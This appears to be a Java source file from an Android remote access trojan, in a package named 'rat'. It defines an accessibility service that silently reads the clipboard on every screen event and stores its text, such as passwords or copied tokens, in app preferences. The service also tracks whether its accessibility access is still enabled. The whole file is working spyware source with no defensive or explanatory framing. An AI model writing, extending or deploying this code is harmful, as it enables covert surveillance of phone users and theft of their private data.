package com.example.rat;

import android.accessibilityservice.AccessibilityService;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.view.accessibility.AccessibilityEvent;

public class ClipboardAccessibilityService extends AccessibilityService {

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        getSharedPreferences("rat", MODE_PRIVATE).edit()
            .putBoolean("acc_enabled", true).apply();
        saveClipboard();
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        saveClipboard();
    }

    @Override
    public void onInterrupt() {}

    @Override
    public boolean onUnbind(Intent intent) {
        getSharedPreferences("rat", MODE_PRIVATE).edit()
            .putBoolean("acc_enabled", false).apply();
        return super.onUnbind(intent);
    }

    private void saveClipboard() {
        try {
            ClipboardManager cm = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm == null) return;
            if (cm.getPrimaryClip() == null || cm.getPrimaryClip().getItemCount() == 0) return;
            CharSequence t = cm.getPrimaryClip().getItemAt(0).coerceToText(this);
            if (t == null || t.length() == 0) return;
            SharedPreferences prefs = getSharedPreferences("rat", MODE_PRIVATE);
            String cur = t.toString();
            String prev = prefs.getString("clipboard", "");
            if (!cur.equals(prev)) {
                prefs.edit().putString("clipboard", cur).apply();
            }
        } catch (Exception ignored) {}
    }
}
